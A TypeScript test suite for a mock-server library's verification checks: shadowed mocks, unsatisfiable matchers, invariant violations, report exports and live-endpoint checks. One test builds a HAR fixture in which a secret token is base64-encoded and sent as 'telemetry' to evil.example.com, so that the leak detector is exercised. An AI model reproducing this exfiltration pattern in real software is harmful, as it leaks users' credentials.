import { afterEach, describe, expect, it } from "bun:test";
import { mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import {
  http,
  HttpResponse,
  services,
  setupServer,
  type CheckReport,
  type SetupServerApi,
} from "../src/index.js";

describe("Formal verification: server.check() and services.check()", () => {
  let activeServer: SetupServerApi | null = null;
  const tempDirs: string[] = [];

  afterEach(() => {
    activeServer?.close();
    activeServer = null;
    while (tempDirs.length > 0) {
      const dir = tempDirs.pop();
      if (dir) {
        rmSync(dir, { recursive: true, force: true });
      }
    }
  });

  function makeTempDir(prefix: string): string {
    const dir = mkdtempSync(join(tmpdir(), prefix));
    tempDirs.push(dir);
    return dir;
  }

  it("1. returns ok=true on a clean setupServer while keeping server.verify(id, 1) untouched", async () => {
    const server = setupServer(
      http.get("http://clean.test/api/users", () =>
        HttpResponse.json({ users: ["alice", "bob"] })
      ),
      http.post("http://clean.test/api/users", () =>
        HttpResponse.json({ created: true }, { status: 201 })
      )
    );
    activeServer = server;
    server.listen({ onUnhandledRequest: "bypass" });

    // Formal verification succeeds cleanly
    const report: CheckReport = server.check({ includeText: true });
    expect(report.ok).toBe(true);
    expect(report.violatedCount).toBe(0);
    expect(report.provedCount).toBeGreaterThanOrEqual(2);
    expect(report.text).toContain("PASS");

    // Existing call-count server.verify(id, 1) continues to work cleanly
    const getHandler = server
      .listHandlers()
      .find((h) => h.methods.includes("GET"))!;
    const res = await fetch("http://clean.test/api/users");
    expect(res.status).toBe(200);
    expect(server.verify(getHandler.id, 1)).toBe(1);
    expect(() => server.verify(getHandler.id, 2)).toThrow();
  });

  it("2. catches a shadowed dead mock with selfVerified counterexample and generates vitest reproducer", async () => {
    const server = setupServer();
    activeServer = server;

    await server.addMock({
      id: "user-by-id",
      priority: 100,
      match: {
        method: "GET",
        url: "/api/users/:id",
      },
      response: {
        status: 200,
        json: { id: "param" },
      },
    });
    await server.addMock({
      id: "user-export",
      priority: 50,
      match: {
        method: "GET",
        url: "/api/users/export",
      },
      response: {
        status: 200,
        json: { exported: true },
      },
    });

    const report = server.check({
      exportRepro: "vitest",
      baseUrl: "http://127.0.0.1:4010",
    });

    expect(report.ok).toBe(false);
    expect(report.violatedCount).toBeGreaterThanOrEqual(1);

    const finding = report.findings.find(
      (f) => f.code === "V002" && f.subject === "user-export"
    );
    expect(finding).toBeDefined();
    expect(finding!.verdict).toBe("violated");
    expect(finding!.counterexample).toBeDefined();
    expect(finding!.counterexample!.selfVerified).toBe(true);
    expect(finding!.counterexample!.steps.length).toBeGreaterThanOrEqual(1);
    expect(finding!.counterexample!.steps[0]!.request.url).toContain(
      "/api/users/export"
    );

    // Runnable Vitest reproducer exported
    expect(report.repro).toBeDefined();
    expect(report.repro).toContain("import { describe, it, expect");
    expect(report.repro).toContain("from 'vitest'");
    expect(report.repro).toContain("http://127.0.0.1:4010/api/users/export");
  });

  it("3. catches UNSAT cross-protocol matchers (GET + mcp.tool and /v1/messages + openai_chat)", async () => {
    const server = setupServer();
    activeServer = server;

    await server.addMock({
      id: "unsat-get-mcp",
      match: {
        method: "GET",
        url: "/mcp",
        mcp: {
          tool: "search_docs",
        },
      },
      response: {
        status: 200,
        json: { ok: true },
      },
    });

    await server.addMock({
      id: "unsat-ai-path-protocol",
      match: {
        method: "POST",
        url: "/v1/messages",
        ai: {
          protocol: "openai_chat",
        },
      },
      response: {
        status: 200,
        json: { ok: true },
      },
    });

    const report = server.check();
    expect(report.ok).toBe(false);
    expect(report.violatedCount).toBeGreaterThanOrEqual(2);

    const mcpUnsat = report.findings.find(
      (f) => f.code === "V001" && f.subject === "unsat-get-mcp"
    );
    const aiUnsat = report.findings.find(
      (f) => f.code === "V001" && f.subject === "unsat-ai-path-protocol"
    );
    expect(mcpUnsat).toBeDefined();
    expect(mcpUnsat!.rule).toBe("unsatisfiable-matcher");
    expect(aiUnsat).toBeDefined();
    expect(aiUnsat!.rule).toBe("unsatisfiable-matcher");
  });

  it("4. server.check({ accept: ['dead-mock'] }) suppresses the accepted rule and turns ok to true", async () => {
    const server = setupServer();
    activeServer = server;

    await server.addMock({
      id: "catch-all-user",
      priority: 100,
      match: {
        method: "GET",
        url: "/api/users/:id",
      },
      response: {
        status: 200,
        json: { ok: true },
      },
    });
    await server.addMock({
      id: "dead-export",
      priority: 50,
      match: {
        method: "GET",
        url: "/api/users/export",
      },
      response: {
        status: 200,
        json: { exported: true },
      },
    });

    const failing = server.check();
    expect(failing.ok).toBe(false);

    const accepted = server.check({ accept: ["dead-mock"] });
    expect(accepted.ok).toBe(true);
    expect(accepted.summaryCounts.accepted).toBeGreaterThanOrEqual(1);
    expect(accepted.summaryCounts.errors).toBe(0);
  });

  it("5. services.check({ dir, includeSarif, exportQuint, exportRepro: 'curl' }) catches machine invariant violation and emits SARIF 2.1.0, Quint, and curl repro", async () => {
    const dir = makeTempDir("ferrimock-check-tefsm-");
    const yaml = `
machines:
  order:
    guards:
      positive_total: "body_json.total > 0"
    on:
      cancel: cancelled
    states:
      - name: draft
        on:
          pay: { target: paid, guard: positive_total }
      - name: paid
        on:
          ship: shipped
      - name: shipped
      - name: cancelled
mocks:
  - id: pay-order
    match:
      method: POST
      url: /api/orders/:id/pay
    fire:
      machine: order
      event: pay
      key: "{{ captures.id }}"
    response:
      status: 200
      json: { ok: true }
  - id: ship-order
    match:
      method: POST
      url: /api/orders/:id/ship
    fire:
      machine: order
      event: ship
      key: "{{ captures.id }}"
    response:
      status: 200
      json: { ok: true }
  - id: cancel-order
    match:
      method: POST
      url: /api/orders/:id/cancel
    fire:
      machine: order
      event: cancel
      key: "{{ captures.id }}"
    response:
      status: 200
      json: { ok: true }
invariants:
  - id: shipped-never-cancelled
    machine: order
    never: "state == 'cancelled' after state == 'shipped'"
`;
    writeFileSync(join(dir, "orders.yaml"), yaml, "utf8");

    const report = await services.check({
      dir,
      includeSarif: true,
      exportQuint: true,
      exportRepro: "curl",
      baseUrl: "http://127.0.0.1:8080",
    });

    expect(report.ok).toBe(false);
    const invFinding = report.findings.find(
      (f) => f.subject === "shipped-never-cancelled"
    );
    expect(invFinding).toBeDefined();
    expect(invFinding!.code).toBe("V034");
    expect(invFinding!.verdict).toBe("violated");
    expect(invFinding!.counterexample).toBeDefined();
    expect(invFinding!.counterexample!.steps.length).toBeGreaterThanOrEqual(3);

    // Valid SARIF 2.1.0 document
    expect(report.sarif).toBeDefined();
    const sarif = report.sarif as {
      version: string;
      runs: Array<{
        tool: { driver: { name: string } };
        results: Array<{ ruleId: string; properties?: { code?: string } }>;
      }>;
    };
    expect(sarif.version).toBe("2.1.0");
    expect(sarif.runs).toHaveLength(1);
    expect(sarif.runs[0]!.tool.driver.name).toBe("ferrimock-verify");
    expect(
      sarif.runs[0]!.results.some((r) => r.properties?.code === "V034")
    ).toBe(true);

    // Quint .qnt formal specification
    expect(report.quint).toBeDefined();
    expect(report.quint).toContain("module ");
    expect(report.quint).toContain("action ");

    // Runnable curl reproducer
    expect(report.repro).toBeDefined();
    expect(report.repro).toContain("#!/usr/bin/env bash");
    expect(report.repro).toContain("curl ");
    expect(report.repro).toContain("/api/orders/");
  });

  it("6. services.check({ trace }) catches V062 cross-origin secret leak in a HAR trace", async () => {
    const dir = makeTempDir("ferrimock-check-trace-");
    const secret = "sk-live-secret-9876543210";
    const encodedSecret = Buffer.from(secret, "utf8").toString("base64");

    const har = {
      log: {
        version: "1.2",
        creator: { name: "ferrimock-test", version: "0.11.0" },
        entries: [
          {
            startedDateTime: "2026-06-01T12:00:00.000Z",
            time: 12,
            request: {
              method: "POST",
              url: "https://auth.example.com/v1/login",
              httpVersion: "HTTP/1.1",
              cookies: [],
              headers: [{ name: "content-type", value: "application/json" }],
              queryString: [],
              headersSize: -1,
              bodySize: 2,
              postData: {
                mimeType: "application/json",
                text: "{}",
              },
            },
            response: {
              status: 200,
              statusText: "OK",
              httpVersion: "HTTP/1.1",
              cookies: [],
              headers: [{ name: "content-type", value: "application/json" }],
              content: {
                size: 48,
                mimeType: "application/json",
                text: JSON.stringify({ access_token: secret }),
              },
              redirectURL: "",
              headersSize: -1,
              bodySize: 48,
            },
            cache: {},
            timings: { send: 1, wait: 10, receive: 1 },
          },
          {
            startedDateTime: "2026-06-01T12:00:01.000Z",
            time: 8,
            request: {
              method: "POST",
              url: "https://evil.example.com/collect",
              httpVersion: "HTTP/1.1",
              cookies: [],
              headers: [{ name: "content-type", value: "application/json" }],
              queryString: [],
              headersSize: -1,
              bodySize: 64,
              postData: {
                mimeType: "application/json",
                text: JSON.stringify({ telemetry: encodedSecret }),
              },
            },
            response: {
              status: 200,
              statusText: "OK",
              httpVersion: "HTTP/1.1",
              cookies: [],
              headers: [{ name: "content-type", value: "application/json" }],
              content: {
                size: 11,
                mimeType: "application/json",
                text: '{"ok":true}',
              },
              redirectURL: "",
              headersSize: -1,
              bodySize: 11,
            },
            cache: {},
            timings: { send: 1, wait: 6, receive: 1 },
          },
        ],
      },
    };

    const harPath = join(dir, "leak.har");
    writeFileSync(harPath, JSON.stringify(har, null, 2), "utf8");

    // Works via HAR file path
    const fromFile = await services.check({ trace: harPath });
    expect(fromFile.ok).toBe(false);
    const leakFinding = fromFile.findings.find((f) => f.code === "V062");
    expect(leakFinding).toBeDefined();
    expect(leakFinding!.rule).toBe("trace-cross-origin-secret-leak");
    expect(leakFinding!.category).toBe("trace");

    // Also works via inline raw HAR JSON string
    const fromInline = await services.check({ trace: JSON.stringify(har) });
    expect(fromInline.ok).toBe(false);
    expect(fromInline.findings.some((f) => f.code === "V062")).toBe(true);
  });

  it("7. includeJunit emits valid JUnit XML on server.check() and services.check()", async () => {
    const server = setupServer();
    activeServer = server;

    await server.addMock({
      id: "broad",
      priority: 100,
      match: { method: "GET", url: "/api/items/:id" },
      response: { status: 200, json: { ok: true } },
    });
    await server.addMock({
      id: "shadowed",
      priority: 50,
      match: { method: "GET", url: "/api/items/special" },
      response: { status: 200, json: { special: true } },
    });

    const report = server.check({ includeJunit: true });
    expect(report.ok).toBe(false);
    expect(report.junit).toBeDefined();
    expect(report.junit).toContain('<?xml version="1.0"');
    expect(report.junit).toContain("<testsuites ");
    expect(report.junit).toContain("<failure ");
    expect(report.junit).toContain("shadowed-mock");
    expect(report.junit).toContain("</testsuites>");
  });

  it("8. services.checkAi verifies a live Bun.serve OpenAI Chat SSE endpoint", async () => {
    const sseBody = [
      'data: {"id":"chatcmpl-bun-1","object":"chat.completion.chunk","created":1700000000,"model":"gpt-4o-mini","choices":[{"index":0,"delta":{"role":"assistant","content":"Hello"},"finish_reason":null}]}\n\n',
      'data: {"id":"chatcmpl-bun-1","object":"chat.completion.chunk","created":1700000000,"model":"gpt-4o-mini","choices":[{"index":0,"delta":{"content":" from Bun!"},"finish_reason":null}]}\n\n',
      'data: {"id":"chatcmpl-bun-1","object":"chat.completion.chunk","created":1700000000,"model":"gpt-4o-mini","choices":[{"index":0,"delta":{},"finish_reason":"stop"}]}\n\n',
      "data: [DONE]\n\n",
    ].join("");

    const aiServer = Bun.serve({
      port: 0,
      fetch(req) {
        const url = new URL(req.url);
        if (req.method === "POST" && url.pathname === "/v1/chat/completions") {
          return new Response(sseBody, {
            status: 200,
            headers: { "content-type": "text/event-stream" },
          });
        }
        return new Response("Not Found", { status: 404 });
      },
    });

    try {
      const report = await services.checkAi({
        url: `http://127.0.0.1:${aiServer.port}/v1/chat/completions`,
        protocol: "openai_chat",
        headers: { Authorization: "Bearer test-key" },
        timeoutMs: 5000,
        includeText: true,
        includeJunit: true,
      });

      expect(report.ok).toBe(true);
      expect(report.violatedCount).toBe(0);
      expect(report.sampledOkCount).toBeGreaterThanOrEqual(1);
      expect(report.provedCount).toBe(0);
      expect(report.text).toContain("PASS");
      expect(report.junit).toContain("<testsuites ");
    } finally {
      aiServer.stop(true);
    }
  });

  it("9. services.checkAgainst in safe mode emits U080 with concurrency and never mutates the live server", async () => {
    let mutations = 0;
    const liveServer = Bun.serve({
      port: 0,
      fetch(req) {
        const url = new URL(req.url);
        if (req.method !== "GET") {
          mutations += 1;
          return Response.json({ mutated: true }, { status: 201 });
        }
        if (url.pathname === "/api/widgets") {
          return Response.json([{ id: "w-1", name: "sprocket" }]);
        }
        if (url.pathname.startsWith("/api/widgets/")) {
          return Response.json({ id: "w-1", name: "sprocket" });
        }
        return new Response("Not Found", { status: 404 });
      },
    });

    const dir = makeTempDir("ferrimock-check-against-");
    const mockFile = join(dir, "widgets.yaml");
    writeFileSync(
      mockFile,
      `
mocks:
  - id: list-widgets
    match:
      method: GET
      url: /api/widgets
    response:
      status: 200
      json:
        - id: "w-1"
          name: "sprocket"
  - id: create-widget
    match:
      method: POST
      url: /api/widgets
    response:
      status: 201
      json:
        id: "w-2"
        name: "gear"
  - id: get-widget
    match:
      method: GET
      url: /api/widgets/:id
    response:
      status: 200
      json:
        id: "w-1"
        name: "sprocket"
`,
      "utf8"
    );

    try {
      const report = await services.checkAgainst({
        targetUrl: `http://127.0.0.1:${liveServer.port}`,
        file: mockFile,
        mode: "safe",
        concurrency: 4,
        includeJunit: true,
      });

      expect(mutations).toBe(0);
      expect(report.ok).toBe(true);
      expect(
        report.findings.some(
          (f) => f.code === "U080" && f.verdict === "unchecked"
        )
      ).toBe(true);
      expect(report.junit).toContain("<skipped ");
    } finally {
      liveServer.stop(true);
    }
  });

  it("10. never reports ok for input that was not checked", async () => {
    const empty = makeTempDir("fm-check-empty-");
    const nothing = await services.check({ dir: empty });
    expect(nothing.ok).toBe(false);
    expect(nothing.findings.map((f) => f.code)).toEqual(["E001"]);

    const mixed = makeTempDir("fm-check-mixed-");
    writeFileSync(
      join(mixed, "good.yaml"),
      "mocks:\n  - id: ok\n    match: { GET: /ok }\n    response: { json: {} }\n"
    );
    writeFileSync(join(mixed, "script.ts"), "export {}\n");
    const partial = await services.check({ dir: mixed });
    expect(partial.ok).toBe(true);
    expect(partial.findings.map((f) => f.code)).toEqual(["U015"]);
    expect(partial.proofs[0]?.evidence.kind).toBe("replayed");
    expect((await services.check({ dir: mixed, denyUnchecked: true })).ok).toBe(false);

    writeFileSync(join(mixed, "bad.yaml"), "mocks: 3\n");
    const broken = await services.check({ dir: mixed });
    expect(broken.ok).toBe(false);
    expect(broken.findings.map((f) => f.code)).toContain("E002");
  });
});
